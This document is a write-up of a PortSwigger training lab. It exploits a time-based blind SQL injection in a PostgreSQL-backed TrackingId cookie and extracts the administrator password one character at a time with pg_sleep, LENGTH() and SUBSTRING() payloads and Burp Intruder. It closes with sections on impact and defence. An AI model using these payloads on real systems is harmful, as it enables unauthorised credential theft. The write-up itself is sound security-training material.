# Lab 14: Blind SQL Injection with Time Delays and Information Retrieval

## Lab Information

| Field | Details |
|---|---|
| Platform | PortSwigger Web Security Academy |
| Vulnerability | Blind SQL Injection |
| Difficulty | Practitioner |
| Attack Technique | Time-Based Blind SQL Injection |
| Database | PostgreSQL |
| Injection Point | `TrackingId` Cookie |
| Tools | Burp Suite Community Edition |
| Testing Tools | Burp Repeater and Intruder |
| Status | Solved |

**Official Lab:** https://portswigger.net/web-security/sql-injection/blind/lab-time-delays-info-retrieval

---

## 1. Objective

Exploit a time-based blind SQL injection vulnerability to retrieve the administrator's password without directly viewing database query results.

The objective was to:

1. Establish a conditional time-based SQL injection technique.
2. Confirm the existence of the administrator account.
3. Determine the administrator password length.
4. Extract the password character by character.
5. Authenticate as the administrator and complete the lab.

## 2. Vulnerability Overview

Blind SQL injection occurs when an application is vulnerable to SQL injection but does not directly expose the results of injected queries.

Time-based blind SQL injection uses deliberate database execution delays to infer information.

In this technique, SQL conditions are constructed so that:

- TRUE condition: The database executes a sleep function.
- FALSE condition: The database executes without an intentional delay.

By observing response times, an attacker can infer whether a particular condition is true or false.

For this exercise, PostgreSQL's `pg_sleep()` function was used.

## 3. Initial Observation

The application accepted HTTP requests containing a `TrackingId` cookie.

The request was captured through Burp Suite Proxy and transferred to Burp Repeater.

The original request returned an immediate response.

This established the baseline needed to distinguish normal responses from deliberately delayed responses.

## 4. Testing Methodology

### Stage A: Establish a Conditional Time-Based Oracle

The first objective was to confirm that database execution delays could be controlled using SQL conditions.

**TRUE condition:**

```sql
';SELECT CASE WHEN (1=1) THEN pg_sleep(10) ELSE pg_sleep(0) END--
```

Observed result:

- Response time: Approximately 10 seconds.
- HTTP status: 200 OK.

**FALSE condition:**

```sql
';SELECT CASE WHEN (1=2) THEN pg_sleep(10) ELSE pg_sleep(0) END--
```

Observed result:

- Response time: Immediate.
- HTTP status: 200 OK.

**Finding:** The database executed the sleep function only when the condition evaluated to TRUE.

This established a working conditional time-based oracle.

### Stage B: Confirm the Administrator Account

The next objective was to determine whether an administrator account existed in the `users` table.

The following condition was tested:

```sql
username='administrator'
```

The complete SQL expression was:

```sql
';SELECT CASE WHEN (username='administrator') THEN pg_sleep(10) ELSE pg_sleep(0) END FROM users--
```

**Observed result:**

- Response time: Approximately 10 seconds.
- HTTP status: 200 OK.

**Finding:** The administrator account existed in the `users` table.

### Stage C: Determine Password Length

PostgreSQL's `LENGTH()` function was used to determine the number of characters in the administrator's password.

Tested condition:

```sql
LENGTH(password)=20
```

Complete SQL expression:

```sql
';SELECT CASE WHEN (username='administrator' AND LENGTH(password)=20) THEN pg_sleep(10) ELSE pg_sleep(0) END FROM users--
```

**Observed result:**

- Response time: Approximately 10 seconds.
- HTTP status: 200 OK.

**Finding:** The administrator's password contained exactly 20 characters.

### Stage D: Character-by-Character Password Extraction

The next step was to retrieve the administrator's password one character at a time.

PostgreSQL's `SUBSTRING()` function was used.

Syntax:

```sql
SUBSTRING(string, start_position, length)
```

Example:

```sql
SUBSTRING(password,1,1)
```

This extracts the first character of the password.

The conditional expression used was:

```sql
';SELECT CASE WHEN (username='administrator' AND SUBSTRING(password,1,1)='a') THEN pg_sleep(10) ELSE pg_sleep(0) END FROM users--
```

The candidate character was changed to test different possibilities.

**Initial manual testing:**

- Candidate `a`: Immediate response.
- Candidate `8`: Approximately 10-second delay.
- Candidate `7`: Immediate response.

This confirmed that the first character was `8`.

### Burp Intruder Configuration

Burp Intruder was used to automate character testing.

Configuration:

| Setting | Configuration |
|---|---|
| Attack Type | Sniper |
| Payload Position | Candidate character only |
| Payload Type | Simple list |
| Character Set | a–z and 0–9 |
| Resource Pool | Custom resource pool |
| Maximum Concurrent Requests | 1 |

The candidate character was marked as the payload position.

The request was then configured to test the possible characters sequentially.

**Important observation:** URL encoding affected how the injected request was processed. The working encoded request was preserved when configuring Intruder.

### Response Analysis

The Intruder results showed that the correct candidate produced a significantly longer response time.

Example evidence from the first-character attack:

| Candidate | HTTP Status | Response Time |
|---|---:|---:|
| 2 | 200 | 167 ms |
| 3 | 200 | 163 ms |
| 4 | 200 | 146 ms |
| 5 | 200 | 168 ms |
| 6 | 200 | 253 ms |
| 7 | 200 | 178 ms |
| **8** | **200** | **10,166 ms** |
| 9 | 200 | 180 ms |

The approximately 10-second delay identified the matching character.

The process was repeated by changing the `SUBSTRING()` position to retrieve the remaining characters.

For example:

```sql
SUBSTRING(password,2,1)
```

Extracts the second character.

The process continued until all 20 password characters had been recovered.

**Credential note:** The recovered password is intentionally excluded from this public report.

## 5. Technical Findings

The exercise demonstrated the following:

1. The `TrackingId` cookie was vulnerable to SQL injection.
2. PostgreSQL conditional execution could be used to introduce controlled delays.
3. The administrator account existed in the `users` table.
4. The administrator password contained 20 characters.
5. `SUBSTRING()` allowed individual password characters to be tested.
6. Burp Intruder automated the character-testing process.
7. URL encoding was important for ensuring that the injected request was processed correctly.
8. Response timing provided information even though the application returned HTTP 200 responses.

## 6. Lab Completion Verification

After retrieving the administrator's password and successfully authenticating, PortSwigger displayed:

**Congratulations, you solved the lab!**

The lab was successfully completed.

## 7. Security Impact

Time-based blind SQL injection can have serious security consequences.

An attacker may be able to:

- Extract usernames and passwords from a database.
- Retrieve confidential information without direct database output.
- Bypass application behaviour that suppresses database errors.
- Perform automated information extraction through repeated timing tests.
- Consume database resources through deliberately delayed queries.

The absence of visible database errors does not mean an application is protected against SQL injection.

## 8. Defensive Recommendations

Developers should implement the following security measures:

### 1. Parameterized Queries

Use prepared statements and parameterized queries instead of dynamically constructing SQL statements using untrusted input.

### 2. Input Handling

Apply appropriate input validation and handling to all user-controlled values, including cookies.

### 3. Database Permissions

Apply the principle of least privilege to database accounts.

### 4. Query Execution Controls

Use appropriate database query timeouts and monitor unusual execution patterns.

### 5. Secure Error Handling

Avoid exposing sensitive database errors, while recognising that suppressing errors alone does not prevent SQL injection.

### 6. Security Testing

Regularly test applications for SQL injection vulnerabilities using authorised security testing processes.

## 9. Lessons Learned

This lab provided practical experience with advanced time-based blind SQL injection.

The most important lessons were:

- How to construct conditional SQL statements.
- How to use response timing as a Boolean information channel.
- How to determine password length using `LENGTH()`.
- How to retrieve individual characters using `SUBSTRING()`.
- How to configure Burp Intruder for sequential character testing.
- Why URL encoding and correct request construction matter.
- Why HTTP 200 responses do not guarantee that an application is secure.

This exercise demonstrated how an attacker can extract sensitive information even when the application does not directly display database query results.

## 10. References

- [PortSwigger: SQL Injection](https://portswigger.net/web-security/sql-injection)
- [PortSwigger: Blind SQL Injection](https://portswigger.net/web-security/sql-injection/blind)
- [PortSwigger: Blind SQL Injection with Time Delays and Information Retrieval](https://portswigger.net/web-security/sql-injection/blind/lab-time-delays-info-retrieval)
- [PostgreSQL Documentation: String Functions](https://www.postgresql.org/docs/current/functions-string.html)
- [PostgreSQL Documentation: Date/Time Functions](https://www.postgresql.org/docs/current/functions-datetime.html)
